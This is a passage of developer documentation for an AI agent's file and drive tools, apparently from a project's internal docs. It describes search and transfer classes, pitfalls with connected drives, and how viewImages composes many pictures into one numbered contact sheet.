| `AgentDriveFindRequest` | what `findFiles` asks one mount: name words (an external drive and a drive with a content index also search content), a folder below which to look (`$pathInMount`), kinds, a change date, a page; one request object for every store's finder. `$pathInMount` is a path in the mount, OR the reference `in` named (`in: drive/<id>`: `findFiles` passes `AgentDrivePath::$reference` and gives a bare `drive/<id>` to the own drive's mount, else the first): a finder that supports `in` resolves a reference to its folder itself, and names one it does not know in `AgentDriveFindResult::$unappliedFilters` |
| `AgentDriveFindResult` | one mount's answer: hits (paths and references of the call's workspace), the place's identity (drive, connection, account), the store's continuation, the filters it could not apply (named, never dropped) |
| `AgentDriveSkippedConnectionDrives` | the connected drives a `findFiles` over every place leaves out because the connection gate refuses them in the call (`AgentDriveSkippedConnectionDrive`: connection id and name, the reason as a fact, the gate's refusal); `buildResultLines()` for the result, `buildGuidanceLines()` for the platform note |
| `AgentDriveMounts` | the mounts of a call (own drive first) and `$omissionNotes`, the places a store does not mount for it (`addOmissionNote()`); `buildStateLines()` is the mount list of `listFiles`, `buildOmissionNoteLines()` the notes for the platform note |
| `AgentDriveFindAnswer` | the merged answer over the mounts of a call (`AgentDriveFindService`) |
| `AgentDriveMountSearch(es)`, `ArgusAgentDriveMountSearch(es)` | one mount's search as a prepared HTTP request, sent side by side through Argus |
| `AgentDriveMountFindOutcome(s)` | what each mount gave a call before the merge (result, refusal, no search, timed out) |
| `AgentDriveFindPlace` | a query word that names exactly one mounted space: the query without it, and that mount as `in` |
| `AgentDrivePlaceLines` | the identity lines of the searched places of one call, one per mount path |
| `AgentDrivePaths` | resolved drive paths, in the order added |
| `AgentFileTransferPlan` | a planned transfer (`AgentFileTransfersService`): the target, every file as a part (folders expanded with their structure), what was refused while planning |
| `AgentFileTransferPart` / `AgentFileTransferParts` | one file of a transfer: its source and the folder of the target mount it lands in, in planned order |
| `AgentFileTransferFolder` / `AgentFileTransferFolders` | one target folder with the sources that land in it (one store call), each folder once |
| `AgentConnectionItemReference` | an item of a connected drive as a tool names it: a reference or provider id, and its connection |
| `AgentConnectionDriveFolderPaths` | the folders of one batch copy found or made so far: provider id by path below the target folder (`''` = the target) |
| `AgentConnectionDriveRootReleases` | the set of `AgentConnectionDriveRootRelease` rows |
| `AgentConnectionDriveRootRuleResolution` / `AgentConnectionDriveRootRuleResolutions` | what an active rule root (`AgentConnectionDriveRoot::RULE_KINDS`) stands for now: the shared drives it covers and, for the whole account and for My Drive, the own drive (`resolvedDriveCount` 0 for MY_DRIVE); one per rule root, as the management view lists them |
| `AgentConnectionDriveSearchContinuation` | where a search inside the roots goes on: the provider's page token and the position inside that page (hits are filtered by the roots); one opaque token bound to its search |
| `AgentConnectionStepContent` | the bytes an upload or content replacement sends, opened right before the write from the step's `contentReference` through `AgentConnectionStepContentSource`: a stream, its exact size and its content type |

## Traps

- A tool that must read a connection asks `findUsableConnectionsOfAccount()`; `findListedConnectionsOfAccount()` hands
  it connections in ERROR.
- A bare provider id held by two connections is refused, not guessed: the answer names both references.
- `moveItem` never crosses drives; across drives the agent copies (`copyFiles`) and trashes on its own.
- A store that keeps a mirror of a connected drive registers `AgentConnectionDriveItemWrittenListener`; without it the
  mirror serves the old name or folder until its next sync.
- `readDocuments` shares the character budget: twenty documents get about 2 000 characters each; the rest of one is
  `readDocument` with `fromPage`.

## Many pictures at a glance: the contact sheet of `viewImages`

More pictures than `AgentFileSourceSettings::$contactSheetAbove` (setting `AgentLimitSettings::VIEW_IMAGES_CONTACT_SHEET_ABOVE`,
default `AgentFileSourceSettings::DEFAULT_CONTACT_SHEET_ABOVE` 6), or `layout` `AgentDriveImagesViewRequestDto::LAYOUT_SHEET`,
come back as ONE numbered image (`AgentFilesMCPPackage::showsViewedPicturesAsContactSheet()`): each picture is rendered
for the model as before (rights, flow rule, Core's decoder `RasterImageDecoder`; tile edge `AgentContactSheetService::TILE_MAX_EDGE_PIXELS`),
then `AgentContactSheetService::composeContactSheet()` scales them into a near-square grid
(`AgentContactSheetService::findColumnCount()`, `AgentContactSheetService::findTileEdgePixels()`) with the number under
each tile (`AgentContactSheetService::LABEL_BAND_PIXELS`) on a JPEG of at most
`AgentContactSheetService::SHEET_MAX_EDGE_PIXELS` (quality `AgentContactSheetService::SHEET_JPEG_QUALITY`). The text
says so (`AgentFilesMCPPackage::VIEW_IMAGES_CONTACT_SHEET_LINE`) and lists `Tile k = <reference> …`. A sheet holds up to
`AgentFileSourceSettings::$maxPerContactSheet` (setting `AgentLimitSettings::VIEW_IMAGES_MAX_PER_CONTACT_SHEET`, default
`AgentFileSourceSettings::DEFAULT_MAX_PER_CONTACT_SHEET` 36, at most `AgentFileSourceSettings::MAX_PER_CONTACT_SHEET_CEILING`);
`layout` `AgentDriveImagesViewRequestDto::LAYOUT_SEPARATE` keeps the pictures one by one (at most `viewImages.maxPerCall`, default 8, for detail); more pictures than a sheet holds are refused with the limit ("call again for the rest"). A
picture that does not decode keeps an empty tile with its number crossed out; a host without a font for the numbers
keeps the tiles and the order of the lines, and the process logs one warning ("contact sheets carry no tile numbers",
the first failure's reason; `AgentContactSheetService::drawTileNumber()` catches the failure of
`annotateTileNumber()`), not one per tile; Core's `app:untrusted-input:check-runtime` reports it as `text-rendering`
UNAVAILABLE (fix: ImageMagick with Freetype and a font package). Pictures composed for the model (a transparent PNG
laid on a background) are written with Core's `RasterImageDecoder::setOutputFormat()` (upper-case `PNG`), so an
allow-list `policy.xml` that lists only upper-case names does not refuse them.

